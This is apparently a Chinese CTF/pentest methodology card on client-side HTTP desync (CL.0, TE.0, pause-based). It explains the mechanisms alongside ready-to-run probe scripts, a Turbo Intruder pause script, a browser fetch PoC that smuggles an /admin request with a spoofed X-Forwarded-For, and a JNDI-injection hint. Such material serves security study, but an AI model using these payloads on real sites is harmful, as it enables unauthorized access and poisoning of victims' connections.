---
title: 客户端侧去同步：CL.0、TE.0 与 pause-based desync
categories: ["web"]
topics:
  - 请求走私
  - 客户端 desync
  - CL.0
  - pause-based desync
  - 浏览器 fetch
signals:
  - 只有单台服务器、没有前后端分离却仍能走私
  - 静态文件或 HEAD 请求的响应体与请求体边界不一致
  - 目标不支持 HTTP/2 但受害者浏览器可访问
  - 存在服务器级重定向（/dir -> /dir/）端点
  - 响应靠关闭连接分隔、无 Content-Length
load_when: 经典 CL.TE 打不动（单服务器/无线程池）却需要走私时，用本卡改打"客户端自己把连接搞脏"的 CL.0/TE.0 与 pause-based 路线。
---

> **适用版本**: HTTP/1.1（RFC 9112）；Chrome/Firefox/Safari 2023+ 的 fetch 语义；Apache httpd < 2.4.53（pause-based）；HTTP Request Smuggler 2.x
> **最后更新**: 2026-12-06
> **覆盖**: CL.0/TE.0 成因、pause-based 三个必要条件、浏览器端 PoC（`mode`/`redirect`/`credentials`）、HEAD 与静态资源载体、与经典 CL.TE 的差异
> **边界**: 报文算术与 CL.TE/TE.CL/TE.TE 基础见 `web-request-smuggling-classic.md`；HTTP/2 降级走私见 `web-http2-desync.md`

## 识别与 Triage

- 目标**只有一台服务器**（无反向代理/CDN），按教科书"走私需要前后端不一致"应该打不动。
- 存在"忽略请求体"的端点：静态资源（`/favicon.ico`、`/robots.txt`、`*.css`）、`HEAD`、服务器级重定向、405/501 处理器。
- 目标**不支持 HTTP/2**（浏览器才会退回 H1.1 并复用连接）。
- 题面要求"受害者访问某个页面"或给了 bot 入口——这正是 CSD 的前提。
- 同源多请求共享 `keep-alive` 连接池。

```bash
# 1) 是否支持 h2（支持则 CSD 基本不可用，除非走 H1-only 代理）
curl -sI --http2 https://T/ | head -1

# 2) CL.0 探针：CL 比实际更长，立即响应=忽略 body，挂住=等 body
printf 'POST /robots.txt HTTP/1.1\r\nHost: T\r\nContent-Length: 40\r\n\r\nGET /404 HTTP/1.1\r\nX: ' | timeout 5 openssl s_client -quiet -connect T:443 -servername T 2>/dev/null | head -5

# 3) 静态资源逐个试（忽略 body 的端点才是载体）
for p in /robots.txt /favicon.ico /sitemap.xml /style.css; do echo "== $p"; printf "POST $p HTTP/1.1\r\nHost: T\r\nContent-Length: 40\r\n\r\nGET /nope HTTP/1.1\r\nX: " | timeout 5 openssl s_client -quiet -connect T:443 -servername T 2>/dev/null | head -2; done

# 4) HEAD 是否读 body
curl -s -o /dev/null -w '%{http_code}\n' -X HEAD https://T/ -H 'Content-Length: 40' --max-time 3

# 5) 服务器级重定向（pause-based 高发点）
curl -sI https://T/example | grep -iE '^(HTTP/|location)'

# 6) 响应边界：没有 CL 说明靠关连接分隔，走私更易成
curl -sI https://T/ | grep -iE 'content-length|transfer-encoding|connection'
```

| 现象 | 推断 |
| --- | --- |
| CL 加长后立即返回静态内容 | 该端点忽略 body，是 CL.0 载体 |
| CL 加长后连接挂住 | 服务端在等 body，不可作载体 |
| 响应无 `Content-Length`、靠关闭分隔 | 后端会把后续字节当新请求，成功率高 |
| 一串请求里只有第 2 个 404 | 前一个请求的 body 被当成下一个请求的起始 |

## 核心知识点

### 1. CL.0：一个完全不读 body 的后端

经典 CL.TE 依赖"前端用 CL、后端用 TE"；CL.0 更简单：**前端按 `Content-Length` 等齐 body，后端根本不读 body**。

```
前端（按 CL 读满 40 字节并转发）:
  POST /robots.txt HTTP/1.1
  Content-Length: 40

  GET /admin HTTP/1.1
  X: <padding>                 <- 作为 body 被一起转发

后端（静态处理器，只读头就回 200）:
  POST /robots.txt -> 200，连接里残留: GET /admin HTTP/1.1\r\nX: ...
下一个请求到来前，这段残留先被解析 -> 变成独立请求
```

三大载体（都"不需要 body"）：**静态资源**（`/favicon.ico`、`/robots.txt`、`/sitemap.xml`、`*.css/js`、图片）、**`HEAD`**（响应与 GET 同但无 body，很多后端根本不读请求 body）、**服务器级重定向/错误处理器**（`/dir`→`/dir/`、405、501 由服务器直接应答）。

CL.0 **不需要 TE 参与**——即使只有"nginx + 内置静态模块"一个进程，两个不同处理阶段的语义差异也足以成立。

### 2. TE.0：后端完全不认 `Transfer-Encoding`

对称的一类：前端认 chunked（重编码后转发），后端把 `Transfer-Encoding: chunked` 当普通头忽略，按"无 body"处理，于是 chunk 大小行与数据成了下一个请求的字节。

```
POST /x HTTP/1.1
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
```

判据与 CL.0 相反：**加 chunked 头后响应变快或报错**，说明后端不解析 chunk 语法。

### 3. pause-based desync：读超时制造的半截请求

不需要任何 CL/TE 冲突，机制是服务端**读超时**：前端逐字节转发 → 客户端只发请求头就停住 → **后端**先触发读超时并**先返回响应**（400/408 或正常响应）→ 后端**没有关闭连接**、放回复用池 → 前端转发下一个请求时，后端把未消耗的 body 当成新请求的开头。

三个必要条件缺一不可：**前端逐字节转发**、**前端超时晚于后端**、**后端超时后保留连接**。Apache httpd 曾被实测命中，**2.4.53 起修复**；触发点常是服务器级重定向 `/example`→`/example/`（响应由服务器自身生成，不等应用层读完 body）。

### 4. 浏览器为什么发得出去

浏览器不允许 JS 设置 `Connection`/`Content-Length`/`Transfer-Encoding`，但 `body` 完全可控——把走私前缀放进 body，就等于让浏览器替你把任意字节写进 TCP 流。

| 目标 | 写法 | 说明 |
| --- | --- | --- |
| 发走私前缀 | `fetch(url,{method:'POST',body:'GET /admin HTTP/1.1\r\nFoo: x'})` | body 可控 |
| 污染"有凭证"池 | `credentials:'include'` | 浏览器对有/无 cookie 分**不同连接池** |
| 看 Connection ID | `mode:'no-cors'` | 便于人工确认同连接 |
| 不跟随重定向 | `mode:'cors'`（跨源必 CORS 失败）或 `redirect:'manual'` | 后者返回 `opaqueredirect`（status 0），行为随浏览器差异，**需实测** |
| 不触发预检 | 简单请求：`GET/POST/HEAD` + `text/plain`/`x-www-form-urlencoded`/`multipart/form-data` | `application/json` 会触发 OPTIONS，破坏时序 |

`mode:'cors'` 的意义：服务端收到畸形请求常回 301/302，若浏览器跟随就会**在新连接上**发第二个请求，污染丢失；让首个响应直接变成 CORS 错误、在 `.catch()` 里结束，连接仍在池中，再用 `location='https://target/'` 顶层导航打出 payload。

### 5. 顶层导航与缓存分区

浏览器缓存按**顶层站点**分区。在 `evil.com` 页面里 `fetch('https://target/')`，被污染的条目落在 `evil.com` 分区，受害者访问 `target` 时用不到。所以投毒步骤必须是 `location='https://target/'`。

### 6. `/favicon.ico` 与 `/robots.txt` 为什么好用

两者几乎存在于所有站点、不属于应用路由、处理器不需要请求体、响应极小、通常不写日志。`HEAD /` 同理：很多前端对 HEAD 直接短路返回头。

### 7. Burp 探测与插件参数

HTTP Request Smuggler 的 **CL.0 攻击类型**会自动调大 `Content-Length` 并观察"多出的字节是否成为下一个请求"。

| 参数 | 作用 | 建议 |
| --- | --- | --- |
| `Attack type` | 走私口径 | 先 `CL.0`，再 `TE.0`，最后 `pause-based` |
| `Requests per connection` | 同连接请求数 | 与 `keepalive_requests` 对齐，常用 40–100 |
| `Pause before` | 让最后一包延迟发出 | pause-based 用，取 CL 的负值 |
| `Connection: keep-alive` | 必须保留 | 插件自动补齐 |
| `Disable HTTP/2` | 强制 H1.1 | 目标支持 h2 时必须关 |

## 攻击链与解题流程

### Step 1：确认目标是 HTTP/1.1 站点

**目的**：客户端 desync 只在 H1.1 连接复用下成立。

**命令**：

```bash
curl -sI --http2 https://T/ -o /dev/null -w '%{http_version}\n'
openssl s_client -connect T:443 -servername T -alpn h2,http/1.1 </dev/null 2>/dev/null | grep -i 'ALPN protocol'
```

**失败分支**：返回 `2` 且 ALPN 选到 `h2` → 浏览器侧 CSD 不可用，改"H1-only 正向代理"变体或直接做服务端走私。

### Step 2：找一个不读 body 的端点

**目的**：确定 CL.0 载体，这是整个攻击的支点。

**命令**：

```python
import socket, ssl
for path in ['/robots.txt','/favicon.ico','/sitemap.xml','/index.html']:
    body = b"GET /zzz HTTP/1.1\r\nHost: T\r\n\r\n"
    req = f"POST {path} HTTP/1.1\r\nHost: T\r\nContent-Length: {len(body)}\r\n\r\n".encode() + body
    s = ssl.create_default_context().wrap_socket(socket.create_connection(("T",443),timeout=5), server_hostname="T")
    s.sendall(req); s.settimeout(2)
    try: print(path, s.recv(200).split(b"\r\n")[0])
    except socket.timeout: print(path, "<hang>")
    s.close()
```

**失败分支**：全部挂住 → 后端都读 body，改试 `HEAD`；`HEAD` 也读则转 pause-based（Step 4）。

### Step 3：验证 body 变成了下一个请求

**目的**：确认残留字节被当成新请求，而不是被吞掉。

**命令**：Repeater 里选 `Send group in sequence (single connection)`，第一个请求 body 放 `GET /404 HTTP/1.1\r\nX: `。若第二条响应变成 404 → 成立。

**失败分支**：第二次仍是正常响应 → 后端"读了 body 但忽略内容"，换静态资源或 HEAD。

### Step 4：pause-based 变体

**目的**：在服务端读超时窗口里放半截请求。

**命令**（Turbo Intruder）：

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=1,
                           requestsPerConnection=100, pipeline=False)
    engine.queue(target.req, pauseMarker=['\r\n\r\n'], pauseTime=60000)  # 只发到空行就暂停
    engine.queue(target.req)   # 超时后的第一个请求会被残留字节污染

def handleResponse(req, interesting):
    table.add(req)
```

**失败分支**：暂停后直接收到超时断开 → 前端先超时；把暂停时间降到前端超时以下、后端超时以上，5s/15s/30s 逐个试。

### Step 5：落地成可利用链

**目的**：从"能走私"走到"拿到权限/flag"。

**命令**：

```javascript
fetch('https://T/robots.txt', {method:'POST', credentials:'include', mode:'no-cors',
  body:'GET /admin HTTP/1.1\r\nHost: internal\r\nX-Forwarded-For: 127.0.0.1\r\n\r\n'})
  .then(()=>{location='https://T/'});   // 顶层导航把残留打出去
```

**失败分支**：走私成功但目标路由不存在 → 改缓存投毒分支（payload 写进 `/` 的缓存条目），注意分区与 `Vary`。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| CL.0 静态资源 | 后端不读 body，前端按 CL 转发 | `POST /robots.txt` + 超长 CL，payload 放 body |
| CL.0 + HEAD | 后端对 HEAD 短路 | `HEAD /` 带 CL 与 body，服务器不消费 |
| TE.0 | 后端不解析 chunked | `0\r\n\r\n` 后接新请求 |
| pause-based | 后端读超时 < 前端口且超时保留连接 | 只发头即停；Apache < 2.4.53 |
| 客户端 CSD | 目标仅 H1.1，受害者可访问 | `credentials:'include'` + 顶层导航 |
| H1-only 正向代理 | 受害者经代理访问 h2 站点 | 代理把 h2 降成 H1.1，复用面回归 |
| 错误诱发型 | 服务端遇畸形输入提前响应 | `Referer: ...?%00`、畸形 `Content-Type`、`%2e%2e%2f` |
| 缓存投毒落地 | 需要持久化效果 | payload 写进顶层导航命中的缓存键 |
| 借浏览器发受限头 | 目标只信任特定 UA/IP | 把 `User-Agent: ${jndi:...}` 塞进 body 前缀 |

与经典 CL.TE 的差异：

| 维度 | 经典 CL.TE | 本卡（CL.0/CSD/pause-based） |
| --- | --- | --- |
| 依赖 | 前端认 CL、后端认 TE | 后端不读 body / 不认 TE / 读超时 |
| 拓扑 | 必须有前后端两级 | **单服务器也可能成立** |
| 谁发请求 | 攻击者自己 | 可以是受害者浏览器（CSD） |
| 协议前提 | H1.1 | H1.1（h2 站点需经 H1-only 代理） |
| 载体 | 任意接受 body 的端点 | 静态资源、HEAD、重定向、错误处理器 |

## 工具与脚本模板

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| Burp + HTTP Request Smuggler | 2023.x / 2.x | CL.0/TE.0/pause-based 自动探测 | `Send group in sequence (single connection)` 关键 |
| Turbo Intruder | 2023.8+ | `pauseMarker`+`pauseTime` 定时暂停 | pause-based 必备 |
| Python | 3.9+ | 裸 socket 探针、可控暂停 | 仅标准库 |
| Chrome DevTools | 任意 | 看 Connection ID 验证同连接 | Network 面板加该列 |

### 脚本 1：CL.0 载体扫描（单请求 + 双请求验证）

```python
#!/usr/bin/env python3
# 用法: python3 cl0.py TARGET_HOST
import socket, ssl, sys, time

HOST = sys.argv[1]; PORT = 443
PATHS = ['/', '/robots.txt', '/favicon.ico', '/sitemap.xml', '/index.html', '/404']
CANARY = 'GET /cl0-canary HTTP/1.1\r\nHost: %s\r\n\r\n' % HOST

def conn():
    return ssl.create_default_context().wrap_socket(
        socket.create_connection((HOST, PORT), timeout=5), server_hostname=HOST)

def read_all(s, limit=4096, timeout=2.0):
    s.settimeout(timeout); out = b''
    try:
        while len(out) < limit:
            c = s.recv(1024)
            if not c: break
            out += c
    except socket.timeout:
        pass
    return out

for p in PATHS:
    body = CANARY.encode()
    req = f"POST {p} HTTP/1.1\r\nHost: {HOST}\r\nContent-Length: {len(body)}\r\n\r\n".encode() + body
    s = conn(); s.sendall(req)
    resp = read_all(s); s.close()
    print(f"{p:14s} {(resp.split(chr(13).encode())[0] if resp else b'<hang>').decode(errors='replace')}")

# 双请求：第二个请求是否被残留字节顶掉
s = conn()
s.sendall(("POST / HTTP/1.1\r\nHost: %s\r\nContent-Length: %d\r\n\r\n" % (HOST, len(CANARY))).encode() + CANARY.encode())
time.sleep(0.3)
s.sendall(b"GET / HTTP/1.1\r\nHost: %s\r\n\r\n" % HOST.encode())
print('--- pair ---'); print(read_all(s, 8192).decode(errors='replace')[:800]); s.close()
```

### 脚本 2：pause-based 探针

```python
#!/usr/bin/env python3
# 用法: python3 pause.py HOST /example 15
import socket, ssl, sys, time
HOST, PATH, PAUSE = sys.argv[1], sys.argv[2], float(sys.argv[3])
s = ssl.create_default_context().wrap_socket(
        socket.create_connection((HOST, 443), timeout=30), server_hostname=HOST)
s.sendall(f"POST {PATH} HTTP/1.1\r\nHost: {HOST}\r\nContent-Length: 34\r\n\r\n".encode())
time.sleep(PAUSE)                                  # 停住，等后端读超时
s.sendall(b"GET /pause-canary HTTP/1.1\r\nFoo: x")  # 补完 body
s.settimeout(10)
try: print(s.recv(4096).decode(errors='replace')[:1200])
except socket.timeout: print('<timeout>')
s.close()
```

判读：第一个响应是 400/408、紧接着出现 **404**（`/pause-canary`）→ 成立；两个响应都 200 → body 被正常消费，换端点。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 在支持 h2 的站点做 CSD | 请求走 h2，连接不复用 | `curl --http2` 看版本；DevTools 看 Protocol |
| 用 `mode:'cors'` 还想读响应体 | 拿到 opaque 响应 | 只把它当"阻止重定向"手段 |
| 忘了 `credentials:'include'` | 污染无 cookie 池，受害者用不到 | 对比两次请求的 Connection ID 与 Cookie |
| 没做顶层导航 | 投毒落在攻击者域分区 | 最终用 `location='https://T/'` |
| PoC 用了 `application/json` | 触发 OPTIONS 预检，时序乱 | 换 `text/plain` |
| 以为 CL.0 需要 TE | 一直找 chunked 差异 | CL.0 只需后端"不读 body" |
| 只看单次响应就判成功 | 立即 200 但后续未被污染 | 必须做同连接双请求验证 |
| pause 时间取错量级 | 第一个响应即 TCP 断开 | 5s/15s/30s 梯度试，看 400/408 |
| 忽略 `Vary` 与缓存键 | 投毒成功但受害者拿不到 | 先读响应头 `Vary` |
| 以为浏览器能设 `Connection` | 写不进，PoC 无效 | 只能通过 body 注入字节 |

## 进阶方向

- **H1-only 正向代理**：企业代理常把 h2 降成 H1.1，等于把"仅支持 h2 的站点"重新暴露到 CSD 面前。
- **超时阈值测绘**：二分法测前端/后端超时秒数，得出稳定可复现的暂停时长。
- **借浏览器打受 IP 限制的服务**：内部服务只信任受害者出口 IP，CSD 就是天然 SSRF 跳板。
- **与缓存投毒组合**：把污染结果落到缓存键上，得到"一次访问、全体命中"。
- **协议嗅探绕过**：部分前端在连接空闲后嗅探首字节判断协议，走私帧可能被误判，值得单独测绘。

## 参考来源

1. PortSwigger Web Security Academy, *Client-side desync attacks* — CL.0 由来、`mode:'no-cors'` PoC、缓存分区与顶层导航要求，https://portswigger.net/web-security/request-smuggling/browser/client-side-desync （访问于 2026-12-06）
2. PortSwigger Research, *Browser-powered desync attacks: US vs EU*（James Kettle, 2022）— 客户端 desync 完整方法论与 pause-based 起源，https://portswigger.net/research/browser-powered-desync-attacks （访问于 2026-12-06）
3. PortSwigger Web Security Academy, *Pause-based desync attacks* — 三个必要条件、Apache 2.4.53 修复、`pauseMarker`/`pauseBefore` 参数，https://portswigger.net/web-security/request-smuggling/browser/pause-based-desync （访问于 2026-12-06）
4. Apache HTTP Server 安全公告页（含 2.4.53 修复记录），https://httpd.apache.org/security/vulnerabilities_24.html （访问于 2026-12-06）
5. RFC 9112, *HTTP/1.1* §6.3（message body length 判定顺序与 CL/TE 优先级），https://www.rfc-editor.org/rfc/rfc9112.html （访问于 2026-12-06）
6. WHATWG *Fetch Standard*（`mode`/`credentials`/`redirect` 语义与连接池划分），https://fetch.spec.whatwg.org/ （访问于 2026-12-06）
7. PortSwigger, *HTTP Request Smuggler* 仓库（CL.0 攻击类型与参数说明），https://github.com/PortSwigger/http-request-smuggler （访问于 2026-12-06）
8. PortSwigger Web Security Academy, *HTTP request smuggling* 总览（与经典 CL.TE/TE.CL 对照入口），https://portswigger.net/web-security/request-smuggling （访问于 2026-12-06）
